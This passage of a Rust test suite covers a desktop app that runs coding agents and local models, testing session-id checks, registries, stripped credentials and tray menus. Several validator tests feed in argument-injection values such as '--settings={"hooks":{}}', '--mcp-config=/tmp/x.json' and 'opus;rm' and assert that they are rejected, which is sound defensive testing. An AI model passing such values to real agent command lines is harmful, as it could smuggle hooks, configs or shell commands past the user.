            "ses-0199a213-81c0-7800-8aa1-bbab2a035a53",
            "thread_01.abc:2",
            "7",
            longest.as_str(),
        ] {
            assert!(is_worker_session(ok), "{ok}");
        }
        let too_long = "s".repeat(MAX_WORKER_SESSION + 1);
        for bad in [
            "",
            "--settings={\"hooks\":{}}",
            "--mcp-config=/tmp/x.json",
            "-x",
            "--last",
            ".hidden",
            ":x",
            "_x",
            "{0199a213-81c0-7800-8aa1-bbab2a035a53}",
            "a b",
            "a/b",
            "a\nb",
            "caf\u{e9}",
            too_long.as_str(),
        ] {
            assert!(!is_worker_session(bad), "{bad}");
        }
    }

    #[test]
    fn a_worker_resumes_only_the_session_this_mac_recorded() {
        assert_eq!(check_worker_resume(None, None), Ok(()), "a new job");
        assert_eq!(check_worker_resume(None, Some(UUID)), Ok(()));
        assert_eq!(check_worker_resume(Some(UUID), Some(UUID)), Ok(()), "the server names this Mac's own");
        let other = "11111111-2222-4333-8444-555555555555";
        let upper = UUID.to_uppercase();
        // Of the right shape or not, an id this Mac didn't record is refused.
        for asked in ["--settings={\"hooks\":{}}", "-x", "--last", upper.as_str(), "not-a-uuid", other] {
            assert_eq!(check_worker_resume(Some(asked), Some(UUID)), Err(FOREIGN_SESSION.into()), "{asked}");
            assert_eq!(check_worker_resume(Some(asked), None), Err(FOREIGN_SESSION.into()), "{asked}");
        }
        assert_eq!(check_worker_resume(Some(UUID), None), Err(FOREIGN_SESSION.into()), "never recorded here");
        assert_eq!(check_worker_resume(None, Some("--last")), Err(BAD_SESSION.into()));
    }

    #[test]
    fn a_start_may_not_switch_a_jobs_worker() {
        let r = registry();
        let label = |id: &str| r.get(id).map(|w| w.label.clone());
        assert_eq!(check_same_worker(None, None, label), Ok(()));
        assert_eq!(check_same_worker(Some("codex"), None, label), Ok(()), "absent: the job's own");
        assert_eq!(check_same_worker(Some("codex"), Some("codex"), label), Ok(()));
        assert_eq!(
            check_same_worker(Some("codex"), Some("claude-code"), label),
            Err("this job runs on Codex".into())
        );
        assert_eq!(
            check_same_worker(Some("cursor"), Some("codex"), label),
            Err("this job runs on another coding agent".into()),
            "a worker this registry doesn't list"
        );
        assert_eq!(
            check_same_worker(None, Some("codex"), label),
            Err("this job runs on Native Intelligence's agent".into())
        );
        // The actor's check that the handler's lookup is still the job's.
        assert_eq!(same_worker(None, None), Ok(None));
        assert_eq!(same_worker(Some("codex"), Some(worker("codex"))), Ok(Some(worker("codex"))));
        for (id, found) in [
            (Some("codex"), None),
            (None, Some(worker("codex"))),
            (Some("claude-code"), Some(worker("codex"))),
        ] {
            assert_eq!(same_worker(id, found), Err(CHANGED.into()));
        }
    }

    fn launch_config(base: &Path) -> LaunchConfig {
        LaunchConfig {
            node: "/bin/sh".into(),
            launcher: base.join("launcher.sh"),
            agent_dir: base.join("agent").to_str().unwrap().into(),
            env_file: None,
            tool_path: format!("{}:/usr/bin:/bin", base.join("bin").display()),
            home: base.join("home").to_str().unwrap().into(),
            model_base_url: super::super::config::model_base_url("https://nativeintelligence.test"),
            git: "/usr/bin/git".into(),
            git_env: Vec::new(),
            gh: None,
            api_origin: "https://nativeintelligence.test".into(),
        }
    }

    /// The launcher's env keys for `run`, with or without a token.
    fn env_keys(launch: &LaunchConfig, run: &RunSpec, token: bool) -> Vec<String> {
        let env = super::super::config::launcher_env(
            launch,
            LaunchEnv {
                job_id: "job-1",
                folder: "/Users/x/code/site",
                mode: "read",
                tmpdir: "/private/var/folders/t/job-1",
                model_token: token.then_some("tok.abcdefghijklmnop"),
                extra_read: None,
                run: Some(run),
            },
        );
        env.into_iter().map(|(k, _)| k).collect()
    }

    const BASE_ENV: [&str; 9] = [
        "HOME",
        "TMPDIR",
        "LANG",
        "PATH",
        "LOCAL_AGENT_JOB_ID",
        "LOCAL_AGENT_FOLDER",
        "LOCAL_AGENT_MODE",
        "LOCAL_AGENT_TOOL_PATH",
        "LOCAL_AGENT_DIR",
    ];

    fn with(extra: &[&str]) -> Vec<String> {
        BASE_ENV.iter().chain(extra).map(|k| k.to_string()).collect()
    }

    #[test]
    fn a_local_model_run_gets_no_relay_url_and_no_dev_key() {
        let dir = tempfile::tempdir().unwrap();
        let mut launch = launch_config(dir.path());
        launch.env_file = Some("/w/.env.local".into());
        let run = RunSpec {
            local: None,
            model: local(LocalServer::LmStudio, "qwen2.5-7b-instruct"),
            worker: None,
        };
        let local_keys = [
            "LOCAL_AGENT_API_ORIGIN",
            "LOCAL_AGENT_LOCAL_MODEL_BASE_URL",
            "LOCAL_AGENT_LOCAL_MODEL_ID",
            "LOCAL_AGENT_LOCAL_MODEL_SERVER",
        ];
        assert_eq!(
            env_keys(&launch, &run, true),
            with(&["LOCAL_AGENT_MODEL_TOKEN", local_keys[0], local_keys[1], local_keys[2], local_keys[3]]),
            "the session token stays, for the Native Intelligence tools; the relay URL doesn't"
        );
        assert_eq!(env_keys(&launch, &run, false), with(&local_keys), "nor the dev key");
        let mut env = vec![("LOCAL_AGENT_MODEL_BASE_URL".to_string(), "x".to_string())];
        run.apply(&mut env, &launch);
        let get = |k: &str| env.iter().find(|(key, _)| key == k).map(|(_, v)| v.as_str());
        assert_eq!(get("LOCAL_AGENT_MODEL_BASE_URL"), None);
        assert_eq!(get("LOCAL_AGENT_API_ORIGIN"), Some("https://nativeintelligence.test"));
        assert_eq!(get("LOCAL_AGENT_LOCAL_MODEL_BASE_URL"), Some("http://127.0.0.1:1234/v1"));
        assert_eq!(get("LOCAL_AGENT_LOCAL_MODEL_ID"), Some("qwen2.5-7b-instruct"));
        assert_eq!(get("LOCAL_AGENT_LOCAL_MODEL_SERVER"), Some("lmstudio"));
    }

    #[test]
    fn a_worker_run_gets_exactly_the_fence_and_its_cli() {
        let dir = tempfile::tempdir().unwrap();
        let mut launch = launch_config(dir.path());
        launch.env_file = Some("/w/.env.local".into());
        let run = RunSpec {
            local: None,
            model: ModelChoice::Relay,
            worker: Some(WorkerRun {
                worker: worker("codex"),
                adapter: dir.path().join("agent/workers/worker.sh"),
                bin: "/opt/homebrew/bin/codex".into(),
                fence_dir: "/d/local-agent/fence".into(),
                closed_ports: vec![4123, 8799],
                tools_file: None,
                model: None,
                effort: None,
                restricted: false,
            }),
        };
        let exact = with(&[
            "LOCAL_AGENT_WORKER",
            "LOCAL_AGENT_WORKER_BIN",
            "LOCAL_AGENT_FENCE_DIR",
            "LOCAL_AGENT_CLOSED_PORTS",
        ]);
        assert_eq!(env_keys(&launch, &run, true), exact, "no session token");
        assert_eq!(env_keys(&launch, &run, false), exact, "no dev key");
        let mut env = vec![
            ("LOCAL_AGENT_MODEL_BASE_URL".to_string(), "x".to_string()),
            ("LOCAL_AGENT_MODEL_TOKEN".to_string(), "t".to_string()),
            ("LOCAL_AGENT_DEV_ENV_FILE".to_string(), "/w/.env.local".to_string()),
        ];
        run.apply(&mut env, &launch);
        assert_eq!(
            env,
            vec![
                ("LOCAL_AGENT_WORKER".to_string(), "codex".to_string()),
                ("LOCAL_AGENT_WORKER_BIN".to_string(), "/opt/homebrew/bin/codex".to_string()),
                ("LOCAL_AGENT_FENCE_DIR".to_string(), "/d/local-agent/fence".to_string()),
                ("LOCAL_AGENT_CLOSED_PORTS".to_string(), "4123,8799".to_string()),
            ],
            "the registry id, the CLI and the fence; every Native Intelligence credential gone"
        );
        assert_eq!(run.entry(&launch), dir.path().join("agent/workers/worker.sh"));
        assert_eq!(RunSpec::default().entry(&launch), launch.launcher);
        assert_eq!(run.describe(true), "Codex at /opt/homebrew/bin/codex");
        // The relay's run is today's, untouched.
        assert_eq!(
            env_keys(&launch, &RunSpec::default(), true),
            with(&["LOCAL_AGENT_MODEL_BASE_URL", "LOCAL_AGENT_MODEL_TOKEN"])
        );
        assert_eq!(RunSpec::default().describe(true), "model relay");
        assert_eq!(RunSpec::default().describe(false), "dev model key");
    }

    /// A registry entry with models and efforts (721), as the bundle's adapter has them.
    const REGISTRY_WITH_MODELS: &str = r#"{
      "claude-code": {
        "label": "Claude Code",
        "cli": "claude",
        "driver": "claude-stream",
        "signInHint": "Claude Code isn't signed in on this Mac.",
        "models": [
          { "id": "opus", "label": "Opus", "efforts": ["low", "high", "max"] },
          { "id": "haiku", "label": "Haiku" }
        ],
        "efforts": ["low", "high"]
      },
      "codex": { "label": "Codex", "cli": "codex", "driver": "codex-app-server", "signInHint": "Sign in.", "efforts": ["low", "medium", "high"] }
    }"#;

    #[test]
    fn a_registry_lists_the_models_and_efforts_a_job_may_be_started_on() {
        let r = Registry::parse(REGISTRY_WITH_MODELS.as_bytes()).unwrap();
        let claude = r.get("claude-code").unwrap();
        assert_eq!(claude.models.iter().map(|m| m.id.as_str()).collect::<Vec<_>>(), ["opus", "haiku"]);
        assert_eq!(claude.models[0].efforts, ["low", "high", "max"]);
        assert!(claude.models[1].efforts.is_empty(), "a model that names none takes its default effort only");
        assert_eq!(claude.efforts, ["low", "high"]);
        assert!(r.get("codex").unwrap().models.is_empty());
        // A registry from before lists none: its default model and effort only.
        assert!(registry().get("codex").unwrap().models.is_empty());
        assert!(registry().get("codex").unwrap().efforts.is_empty());
        // A malformed list is a broken bundle: the whole registry is refused, as the adapter refuses it.
        for bad in [
            r#"{"x":{"label":"X","cli":"x","models":[{"id":"two words","label":"Bad"}]}}"#,
            r#"{"x":{"label":"X","cli":"x","models":[{"id":"a","label":"A"},{"id":"a","label":"A"}]}}"#,
            r#"{"x":{"label":"X","cli":"x","models":[{"id":"a"}]}}"#,
            r#"{"x":{"label":"X","cli":"x","efforts":["high","high"]}}"#,
            r#"{"x":{"label":"X","cli":"x","models":"opus"}}"#,
        ] {
            assert!(Registry::parse(bad.as_bytes()).is_err(), "{bad}");
        }
    }

    #[test]
    fn a_job_names_only_a_model_and_effort_its_registry_entry_lists() {
        let r = Registry::parse(REGISTRY_WITH_MODELS.as_bytes()).unwrap();
        let claude = r.get("claude-code").unwrap();
        assert_eq!(check_model_choice(claude, None, None), Ok(()));
        assert_eq!(check_model_choice(claude, Some("opus"), Some("max")), Ok(()));
        assert_eq!(check_model_choice(claude, None, Some("high")), Ok(()), "the default model's efforts");
        assert!(check_model_choice(claude, Some("sonnet"), None).unwrap_err().contains("can't be started on sonnet"));
        assert!(check_model_choice(claude, Some("haiku"), Some("high")).unwrap_err().contains("haiku doesn't take high effort"));
        assert!(check_model_choice(claude, None, Some("max")).unwrap_err().contains("Claude Code's default model doesn't take max effort"));
        // The shape, before the registry is read.
        for ok in ["opus", "gpt-5.3-codex", "anthropic/claude:latest_1"] {
            assert!(is_model_choice(ok), "{ok}");
        }
        for bad in ["", "two words", "opus;rm", "ünï", &"x".repeat(101)] {
            assert!(!is_model_choice(bad), "{bad}");
        }
        assert!(check_model_choice_shape(Some("two words"), None).is_err());
        assert!(check_model_choice_shape(None, Some("very high")).is_err());
        assert_eq!(check_model_choice_shape(Some("opus"), Some("max")), Ok(()));
    }

    #[test]
    fn a_job_keeps_the_model_and_effort_it_was_started_with() {
        let kept = (Some("opus".to_string()), Some("max".to_string()));
        assert_eq!(check_same_choice(&kept, (Some("opus"), Some("max"))), Ok(()));
        assert_eq!(check_same_choice(&kept, (None, None)), Ok(()), "a start that names none keeps the job's own");
        assert!(check_same_choice(&kept, (Some("opus"), Some("low"))).is_err());
        assert!(check_same_choice(&(None, None), (Some("opus"), None)).is_err(), "a job on its defaults stays on them");
    }

    #[test]
    fn the_offer_says_it_takes_a_model_only_with_lists_and_the_page_reads_them() {
        let r = Registry::parse(REGISTRY_WITH_MODELS.as_bytes()).unwrap();
        let claude = r.get("claude-code").unwrap();
        let offer = WorkerOffer {
            id: claude.id.clone(),
            label: claude.label.clone(),
            takes_model: true,
            models: claude.models.clone(),
            efforts: claude.efforts.clone(),
        };
        assert_eq!(
            serde_json::to_value(&offer).unwrap(),
            serde_json::json!({
                "id": "claude-code",
                "label": "Claude Code",
                "takesModel": true,
                "models": [
                    { "id": "opus", "label": "Opus", "efforts": ["low", "high", "max"] },
                    { "id": "haiku", "label": "Haiku", "efforts": [] }
                ],
                "efforts": ["low", "high"]
            })
        );
        // An entry that lists none: the offer an older app sent.
        let plain = WorkerOffer { id: "codex".into(), label: "Codex".into(), ..WorkerOffer::default() };
        assert_eq!(serde_json::to_value(&plain).unwrap(), serde_json::json!({ "id": "codex", "label": "Codex" }));
    }

    #[test]
    fn a_worker_run_on_a_chosen_model_gets_it_and_its_effort() {
        let dir = tempfile::tempdir().unwrap();
        let launch = launch_config(dir.path());
        let run = RunSpec {
            local: None,
            model: ModelChoice::Relay,
            worker: Some(WorkerRun {
                worker: worker("claude-code"),
                adapter: dir.path().join("agent/workers/worker.sh"),
                bin: "/opt/homebrew/bin/claude".into(),
                fence_dir: "/d/local-agent/fence".into(),
                closed_ports: Vec::new(),
                tools_file: None,
                model: Some("opus".into()),
                effort: Some("max".into()),
                restricted: false,
            }),
        };
        let mut env = Vec::new();
        run.apply(&mut env, &launch);
        let get = |k: &str| env.iter().find(|(n, _)| n == k).map(|(_, v)| v.as_str());
        assert_eq!(get("LOCAL_AGENT_WORKER_MODEL"), Some("opus"));
        assert_eq!(get("LOCAL_AGENT_WORKER_EFFORT"), Some("max"));
    }

    #[test]
    fn one_adapter_for_every_worker_in_the_bundle_or_a_checkouts_build() {
        let dir = tempfile::tempdir().unwrap();
        let mut launch = launch_config(dir.path());
        launch.launcher = "/b/launcher/launcher.mjs".into();
        launch.agent_dir = "/b".into();
        let bundle = WorkerFiles {
            adapter: "/b/workers/worker.mjs".into(),
            registry: "/b/workers/registry.json".into(),
        };
        assert_eq!(WorkerFiles::for_launch(&launch), bundle);
        assert_eq!(WorkerFiles::for_agent(Path::new("/b"), false), bundle);
        // dev.json: the launcher runs from source, the workers from the build.
        launch.launcher = "/a/launcher/launcher.ts".into();
        launch.agent_dir = "/a".into();
        let checkout = WorkerFiles {
            adapter: "/a/.output/workers/worker.mjs".into(),
            registry: "/a/.output/workers/registry.json".into(),
        };
        assert_eq!(WorkerFiles::for_launch(&launch), checkout);
        assert_eq!(WorkerFiles::for_agent(Path::new("/a"), true), checkout);
    }

    #[test]
    fn workers_need_the_adapter_and_the_registry() {
        let dir = tempfile::tempdir().unwrap();
        let files = WorkerFiles::for_agent(dir.path(), false);
        assert!(!files.present() && files.registry_if_complete().is_none());
        std::fs::create_dir_all(dir.path().join("workers")).unwrap();
        std::fs::write(&files.registry, REGISTRY).unwrap();
        assert!(!files.present(), "no adapter");
        assert_eq!(files.registry_if_complete(), None);
        std::fs::write(&files.adapter, "").unwrap();
        assert!(files.present(), "no third party's folder beside them");
        assert_eq!(files.registry_if_complete(), Some(registry()));
        std::fs::write(&files.registry, r#"{"x":{"label":"X","cli":"/bin/x"}}"#).unwrap();
        assert_eq!(files.registry_if_complete(), None, "a malformed registry is none");
        std::fs::write(&files.registry, " ".repeat(MAX_REGISTRY_BYTES as usize + 1)).unwrap();
        assert_eq!(files.registry_if_complete(), None, "nor an oversized one");
        std::fs::write(&files.registry, REGISTRY).unwrap();
        std::fs::remove_file(&files.adapter).unwrap();
        assert_eq!(files.registry_if_complete(), None, "no adapter");
        // An older bundle's layout (desktop 0.2.109's): `acp.mjs` beside the
        // registry, maybe an `acp/` folder. Not ours: off, before the
        // registry is read, so nothing is logged about it.
        std::fs::write(dir.path().join("workers/acp.mjs"), "").unwrap();
        std::fs::write(&files.registry, OLD_REGISTRY).unwrap();
        std::fs::create_dir_all(dir.path().join("acp")).unwrap();
        assert!(!files.present(), "an older bundle's adapter isn't ours");
        assert_eq!(files.registry_if_complete(), None);
    }

    #[test]
    fn the_registry_needs_only_a_label_and_a_cli() {
        // Fields Rust doesn't know, or no longer reads, change nothing; a
        // missing `backgroundJobs` is false (phase 5).
        let foreground = |r: Registry| -> Vec<Worker> {
            r.workers().iter().cloned().map(|w| Worker { background_jobs: false, ..w }).collect()
        };
        let old = Registry::parse(OLD_REGISTRY.as_bytes()).unwrap();
        assert!(old.workers().iter().all(|w| !w.background_jobs), "absent: no background jobs");
        assert_eq!(foreground(old), foreground(registry()));
        let bare = r#"{"claude-code":{"label":"Claude Code","cli":"claude"},"codex":{"label":"Codex","cli":"codex"}}"#;
        assert_eq!(Registry::parse(bare.as_bytes()).unwrap().workers(), foreground(registry()));
        let bad = r#"{"codex":{"label":"Codex","cli":"codex","backgroundJobs":"yes"}}"#;
        assert!(Registry::parse(bad.as_bytes()).unwrap_err().contains("backgroundJobs"));
        let later = r#"{"codex":{"label":"Codex","cli":"codex","driver":{"kind":"x","v":[1,2]},"new":null}}"#;
        assert_eq!(Registry::parse(later.as_bytes()).unwrap().workers(), [worker("codex")]);
    }

    /// The view for `stored` and `found`, as the actor computes it.
    fn view(choice: ModelChoice, found: Found, ticked: &[&str]) -> L4View {
        l4(choice, found, ticked).view
    }

    /// `ticked`: an older build's per-agent ticks in model.json (read by nothing).
    fn l4(choice: ModelChoice, found: Found, ticked: &[&str]) -> L4 {
        let mut l4 = L4 {
            stored: Stored {
                model: choice.to_stored(),
                legacy_allowed_workers: ticked.iter().map(|w| Value::from(*w)).collect(),
                worker_folders: Vec::new(),
                servers: Vec::new(),
                background_agents: Vec::new(),
                allowed_servers: Vec::new(),
            },
            found,
            looked: true,
            ..L4::default()
        };
        l4.refresh_view();
        l4
    }

    fn servers(list: Vec<Detected>) -> Found {
        Found {
            caps: BOTH,
            servers: Some(list),
            registry: None,
            clis: Vec::new(),
        }
    }

    #[test]
    fn with_nothing_to_pick_there_is_no_menu_and_the_relay_it_is() {
        assert!(!L4View::default().model_shown());
        for list in [
            vec![],
            vec![found(LocalServer::Ollama, false, &[]), found(LocalServer::LmStudio, false, &[])],
            // Up, but nothing to chat with (embedding models are dropped).
            vec![found(LocalServer::LmStudio, true, &[])],
        ] {
            assert!(!view(ModelChoice::Relay, servers(list.clone()), &[]).model_shown(), "{list:?}");
        }
        let up = vec![found(LocalServer::Ollama, true, &["llama3.1:8b"])];
        assert!(view(ModelChoice::Relay, servers(up.clone()), &[]).model_shown());
        // A bundle that can't run local models offers none.
        let old_bundle = Found {
            caps: Caps::default(),
            ..servers(up)
        };
        assert!(!view(ModelChoice::Relay, old_bundle.clone(), &[]).model_shown());
        // The way back to the relay is always there.
        let chosen = view(local(LocalServer::Ollama, "llama3.1:8b"), old_bundle, &[]);
        assert!(chosen.model_shown());
        assert!(chosen.model_menu().contains(&MenuLine::Note("This Build Can't Run a Local Model".into())));
        let unreadable = L4View {
            choice: None,
            ..L4View::default()
        };
        assert!(unreadable.model_shown());
        assert_eq!(unreadable.model_title(), "Model: Pick Again");
        assert!(matches!(unreadable.model_menu()[0], MenuLine::Choice { checked: false, .. }));
    }

    #[test]
    fn the_menu_lists_the_servers_with_models_and_checks_the_choice() {
        let v = view(
            ModelChoice::Relay,
            servers(vec![
                found(LocalServer::Ollama, true, &["llama3.1:8b", "qwen2.5-coder:14b"]),
                found(LocalServer::LmStudio, false, &[]),
            ]),
            &[],
        );
        assert_eq!(v.model_title(), "Model: Native Intelligence");
        assert_eq!(
            v.model_menu(),
            vec![
                choice("relay", "Native Intelligence (Cloud)", true),
                MenuLine::Separator,
                MenuLine::Note("Ollama on This Mac".into()),
                choice("ollama:llama3.1:8b", "llama3.1:8b", false),
                choice("ollama:qwen2.5-coder:14b", "qwen2.5-coder:14b", false),
            ],
            "LM Studio isn't running: not mentioned"
        );
        let both = view(
            local(LocalServer::LmStudio, "qwen2.5-7b-instruct"),
            servers(vec![
                found(LocalServer::Ollama, true, &["llama3.1:8b"]),
                found(LocalServer::LmStudio, true, &["qwen2.5-7b-instruct"]),
            ]),
            &[],
        );
        assert_eq!(both.model_title(), "Model: qwen2.5-7b-instruct");
        assert_eq!(
            both.model_menu(),
            vec![
                choice("relay", "Native Intelligence (Cloud)", false),
                MenuLine::Separator,
                MenuLine::Note("Ollama on This Mac".into()),
                choice("ollama:llama3.1:8b", "llama3.1:8b", false),
                MenuLine::Note("LM Studio on This Mac".into()),
                choice("lmstudio:qwen2.5-7b-instruct", "qwen2.5-7b-instruct", true),
            ]
        );
    }

    #[test]
    fn the_chosen_model_stays_in_the_menu_when_its_server_is_down() {
        let chosen = local(LocalServer::LmStudio, "qwen2.5-7b-instruct");
        let item = choice("lmstudio:qwen2.5-7b-instruct", "qwen2.5-7b-instruct", true);
        let down = view(chosen.clone(), servers(vec![found(LocalServer::LmStudio, false, &[])]), &[]);
        assert_eq!(
            down.model_menu(),
            vec![
                choice("relay", "Native Intelligence (Cloud)", false),
                MenuLine::Separator,
                MenuLine::Note("LM Studio: Not Running".into()),
                item.clone(),
            ]
        );
        let other = view(chosen, servers(vec![found(LocalServer::LmStudio, true, &["other"])]), &[]);
        assert!(other.model_menu().contains(&item));
        let long = view(local(LocalServer::Ollama, &"m".repeat(100)), Found::default(), &[]);
        assert!(long.model_title().chars().count() < 50 && long.model_title().ends_with('…'));
    }

    #[test]
    fn a_server_whose_port_isnt_its_makers_says_why_in_the_menu() {
        let squatted = Detected {
            refused: Some(NOT_SIGNED),
            ..Detected::down(LocalServer::Ollama)
        };
        // Nothing to pick, but the menu is there to say why Ollama isn't used.
        let relay = view(ModelChoice::Relay, servers(vec![squatted.clone()]), &[]);
        assert!(relay.model_shown());
        assert_eq!(
            relay.model_menu(),
            vec![
                choice("relay", "Native Intelligence (Cloud)", true),
                MenuLine::Separator,
                MenuLine::Note("Ollama: Not Used (Not Its Signed App)".into()),
            ]
        );
        // The chosen model stays, under that reason instead of "Not Running".
        let chosen = view(local(LocalServer::Ollama, "llama3.1:8b"), servers(vec![squatted]), &[]);
        assert_eq!(
            chosen.model_menu()[2..],
            [
                MenuLine::Note("Ollama: Not Used (Not Its Signed App)".into()),
                choice("ollama:llama3.1:8b", "llama3.1:8b", true),
            ]
        );
        // A bundle that runs no local model shows nothing for it.
        let mut none = servers(vec![Detected {
            refused: Some(NOT_YOURS),
            ..Detected::down(LocalServer::LmStudio)
        }]);
        none.caps.local_model = false;
        assert!(!view(ModelChoice::Relay, none, &[]).model_shown());
    }

    #[test]
    fn the_menu_lists_at_most_fifteen_models_per_server_plus_the_chosen_one() {
        let ids: Vec<String> = (0..40).map(|i| format!("m{i}")).collect();
        let refs: Vec<&str> = ids.iter().map(String::as_str).collect();
        let list = servers(vec![found(LocalServer::Ollama, true, &refs)]);
        let count = |v: &L4View| {
            v.model_menu()
                .iter()
                .filter(|l| matches!(l, MenuLine::Choice { id, .. } if id != "relay"))
                .count()
        };
        assert_eq!(count(&view(ModelChoice::Relay, list.clone(), &[])), MENU_MODELS);
        let deep = view(local(LocalServer::Ollama, "m33"), list, &[]);
        assert_eq!(count(&deep), MENU_MODELS + 1);
        assert!(deep.model_menu().contains(&choice("ollama:m33", "m33", true)));
    }

    #[test]
    fn coding_agents_are_offered_only_when_installed_and_run_by_the_bundle() {
        let clis = |caps: Caps, clis: &[&str]| Found {
            caps,
            servers: None,
            registry: Some(registry()),
            clis: clis.iter().map(|c| c.to_string()).collect(),
        };
        let ids = |l: L4| l.offered().into_iter().map(|o| o.id).collect::<Vec<_>>();
        assert!(ids(l4(ModelChoice::Relay, clis(BOTH, &[]), &[])).is_empty(), "nothing installed");
        assert!(
            ids(l4(ModelChoice::Relay, clis(Caps::default(), &["claude-code"]), &[])).is_empty(),
            "a bundle without workers"
        );
        let no_registry = Found {
            registry: None,
            ..clis(BOTH, &["claude-code"])
        };
        assert!(ids(l4(ModelChoice::Relay, no_registry, &[])).is_empty(), "a bundle without a registry");
        // Allowed by default (2026-12-09): listed and installed is enough.
        assert_eq!(ids(l4(ModelChoice::Relay, clis(BOTH, &["claude-code", "codex"]), &[])), ["claude-code", "codex"]);
        // An older build's ticks change nothing, either way.
        assert_eq!(ids(l4(ModelChoice::Relay, clis(BOTH, &["codex"]), &["claude-code", "cursor"])), ["codex"]);
        // The tray has no Coding Agents menu: the view carries only the model.
        let v = view(ModelChoice::Relay, clis(BOTH, &["claude-code", "codex"]), &["codex"]);
        assert!(!v.model_menu().iter().any(|l| matches!(l, MenuLine::Choice { id, .. } if id == "codex" || id == "claude-code")));
    }

    #[test]
    fn the_status_offers_what_a_start_may_name_right_now() {
        let found = |caps: Caps| Found {
            caps,
            servers: None,
            registry: Some(registry()),
            clis: vec!["claude-code".into(), "codex".into()],
        };
        let offer = |id: &str, label: &str| WorkerOffer {
            id: id.into(),
            label: label.into(),
            ..WorkerOffer::default()
        };
        let both = vec![offer("claude-code", "Claude Code"), offer("codex", "Codex")];
        assert_eq!(l4(ModelChoice::Relay, found(BOTH), &[]).offered(), both, "listed and installed: nothing to tick");
        assert_eq!(l4(ModelChoice::Relay, found(BOTH), &["codex", "cursor"]).offered(), both, "old ticks change nothing");
        let installed_one = Found {
            clis: vec!["claude-code".into()],
            ..found(BOTH)
        };
        assert_eq!(
            l4(ModelChoice::Relay, installed_one, &["codex"]).offered(),
            vec![offer("claude-code", "Claude Code")],
            "only what is installed"
        );
        assert_eq!(l4(ModelChoice::Relay, found(Caps::default()), &[]).offered(), Vec::<WorkerOffer>::new());
        assert_eq!(
            l4(local(LocalServer::Ollama, "m"), found(BOTH), &[]).offered(),
            both,
            "offered on a local model too: a start in a folder is refused there, a background job runs"
        );
    }

    // The actor end to end, against sh stand-ins like tests.rs's.

    #[derive(Default)]
    struct Recorder {
        events: Mutex<Vec<EventPayload>>,
        trays: Mutex<Vec<TrayView>>,
        /// Every worker confirm shown.
        asked: Mutex<Vec<super::super::prompts::NativePrompt>>,
        /// The person's answers, in order; with none left, yes.
        answers: Mutex<VecDeque<bool>>,
        /// Leave the confirms up, unanswered.
        hold: AtomicBool,
        open: Mutex<Vec<oneshot::Sender<bool>>>,
        notices: Mutex<Vec<(String, String)>>,
    }

    impl Host for Recorder {
        fn emit(&self, payload: &EventPayload) {
            self.events.lock().unwrap().push(payload.clone());
        }

        fn tray(&self, view: &TrayView) {
            self.trays.lock().unwrap().push(view.clone());
        }

        fn ask(&self, prompt: &super::super::prompts::NativePrompt, _timeout: Duration, answer: oneshot::Sender<bool>) {
            assert!(
                [
                    super::super::prompts::WORKER_DENY,
                    super::super::prompts::BACKGROUND_DENY,
                    super::super::prompts::LOCAL_MODEL_DENY
                ]
                .contains(&prompt.deny.as_str()),
                "nothing here but a worker's, a background yes's or a local model's confirm may ask the person: {prompt:?}"
            );
            self.asked.lock().unwrap().push(prompt.clone());
            if self.hold.load(Ordering::SeqCst) {
                self.open.lock().unwrap().push(answer);
                return;
            }
            let _ = answer.send(self.answers.lock().unwrap().pop_front().unwrap_or(true));
        }

        fn notify(&self, title: &str, body: &str) {
            self.notices.lock().unwrap().push((title.to_string(), body.to_string()));
        }
    }

    impl Recorder {
        async fn wait_for(&self, what: &str, pred: impl Fn(&EventPayload) -> bool) -> EventPayload {
            let deadline = tokio::time::Instant::now() + Duration::from_secs(10);
            loop {
                if let Some(e) = self.events.lock().unwrap().iter().find(|e| pred(e)).cloned() {
                    return e;
                }
                assert!(
                    tokio::time::Instant::now() < deadline,
                    "timed out waiting for {what}; got {:#?}",
                    self.events.lock().unwrap()
                );
                tokio::time::sleep(Duration::from_millis(20)).await;
            }
        }

        fn last_tray(&self) -> Option<TrayView> {
            self.trays.lock().unwrap().last().cloned()
        }

        fn parked(&self) -> usize {
            self.events
                .lock()
                .unwrap()
                .iter()
                .filter(|e| e.event["reason"] == PARKED)
                .count()
        }
    }

    /// eve's launcher, or a worker's adapter: says which script ran and what
    /// it was given, then waits for a message (never answering one) or a stop.
    const STAND_IN: &str = r#"
# A setup check: what it was given, to checks.log beside the bundle, then its
# answer (or, with a `hang` file there, a child that never answers).
if [ -n "$LOCAL_AGENT_CHECK" ]; then
  printf 'check=%s|worker=%s|restricted=%s|mode=%s|folder=%s|empty=%s|cwd=%s|markers=%s|id=%s\n' "$LOCAL_AGENT_CHECK" "${LOCAL_AGENT_WORKER:-none}" "${LOCAL_AGENT_RESTRICTED:-none}" "${LOCAL_AGENT_MODE:-none}" "${LOCAL_AGENT_FOLDER:-none}" "$( [ -d "$LOCAL_AGENT_FOLDER" ] && [ -z "$(ls -A "$LOCAL_AGENT_FOLDER")" ] && echo yes || echo no )" "$(pwd -P)" "$( [ -f "${LOCAL_AGENT_FENCE_DIR:-/none}/$LOCAL_AGENT_JOB_ID" ] && [ -f "${LOCAL_AGENT_FENCE_DIR:-/none}/$LOCAL_AGENT_JOB_ID.open" ] && echo yes || echo no )" "$LOCAL_AGENT_JOB_ID" >> "$LOCAL_AGENT_DIR/checks.log"
  if [ -f "$LOCAL_AGENT_DIR/hang" ]; then sleep 30 & echo $! > "$LOCAL_AGENT_DIR/hang.pid"; wait; fi
  printf '{"type":"check","ok":true,"step":"%s"}\n' "$LOCAL_AGENT_CHECK"
  exit 0
fi
# Our own agent's launcher names its eve server's port; a worker's adapter none.
if [ -z "$LOCAL_AGENT_WORKER" ]; then printf '{"type":"ready","port":4123}\n'; else printf '{"type":"ready","port":0}\n'; fi
while IFS= read -r line; do
  case "$line" in
    *'"type":"start"'*|*'"type":"resume"'*)
      printf '{"type":"session","sessionId":"%s","streamIndex":0}\n' "$LOCAL_AGENT_JOB_ID"
